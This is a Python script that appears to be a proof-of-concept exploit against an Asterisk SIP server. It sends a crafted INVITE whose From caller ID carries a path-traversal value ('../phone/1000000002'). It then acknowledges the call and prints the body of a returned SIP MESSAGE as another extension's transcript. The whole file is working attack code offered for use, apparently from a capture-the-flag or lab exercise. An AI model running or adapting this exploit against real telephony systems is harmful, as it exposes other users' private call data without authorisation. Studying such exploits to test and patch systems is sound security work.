#!/usr/bin/env python3
import random, re, socket, sys


def sip_message(method, target, host, local_ip, local_port, call_id, tag, to_tag, cseq):
    headers = [
        f"{method} sip:{target}@{host} SIP/2.0",
        f"Via: SIP/2.0/UDP {local_ip}:{local_port};branch=z9hG4bK{random.randrange(2**31):08x}",
        f"From: <sip:radio@{host}>;tag={tag}",
        f"To: <sip:{target}@{host}>{';tag=' + to_tag if to_tag else ''}",
        f"Call-ID: {call_id}@{local_ip}",
        f"CSeq: {cseq} {method}",
        "Max-Forwards: 70",
        f"Contact: <sip:radio@{local_ip}:{local_port}>",
        "Content-Length: 0",
    ]
    return "\r\n".join(headers) + "\r\n\r\n"


def main():
    if len(sys.argv) < 2:
        print("usage: python3 v2_asterisk.py <ip>")
        return 1
    host = sys.argv[1]
    local_port = random.randrange(20000, 40000)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(3)
    sock.bind(("0.0.0.0", local_port))
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    probe.connect((host, 5060))
    local_ip = probe.getsockname()[0]
    probe.close()

    call_id = f"v2{random.randrange(10**9)}"
    tag = f"{random.randrange(2**32):08x}"
    cid = "../phone/1000000002"
    sdp = (
        "v=0\r\n"
        f"o=c {random.randrange(10**9)} {random.randrange(10**9)} IN IP4 {local_ip}\r\n"
        "s=c\r\n"
        f"c=IN IP4 {local_ip}\r\n"
        "t=0 0\r\n"
        f"m=audio {local_port} RTP/AVP 0\r\n"
        "a=rtpmap:0 PCMU/8000\r\n"
    )
    invite = sip_message("INVITE", "5", host, local_ip, local_port, call_id, tag, "", 1)
    invite = invite.replace("Content-Length: 0", f"Content-Length: {len(sdp)}")
    invite = invite.replace("\r\n\r\n", f"\r\nContent-Type: application/sdp\r\n\r\n{sdp}", 1)
    invite = invite.replace("From: <sip:radio@", f"From: <sip:{cid}@", 1)
    sock.sendto(invite.encode(), (host, 5060))

    transcript = None
    to_tag = ""
    for _ in range(20):
        try:
            data, _ = sock.recvfrom(65535)
        except socket.timeout:
            break
        text = data.decode(errors="replace")
        if "200 OK" in text.split("\r\n", 1)[0]:
            m = re.search(r"To:.*?tag=([^\r\n;>]+)", text)
            if m:
                to_tag = m.group(1)
            ack = sip_message("ACK", "5", host, local_ip, local_port, call_id, tag, to_tag, 1)
            sock.sendto(ack.encode(), (host, 5060))
            continue
        if text.startswith("MESSAGE "):
            body = text.split("\r\n\r\n", 1)[-1]
            transcript = body.strip()
            break
    if transcript:
        print(transcript)
        bye = sip_message("BYE", "5", host, local_ip, local_port, call_id, tag, to_tag, 3)
        sock.sendto(bye.encode(), (host, 5060))
        return 0
    print("[-] no transcript header")
    return 1


if __name__ == "__main__":
    sys.exit(main())
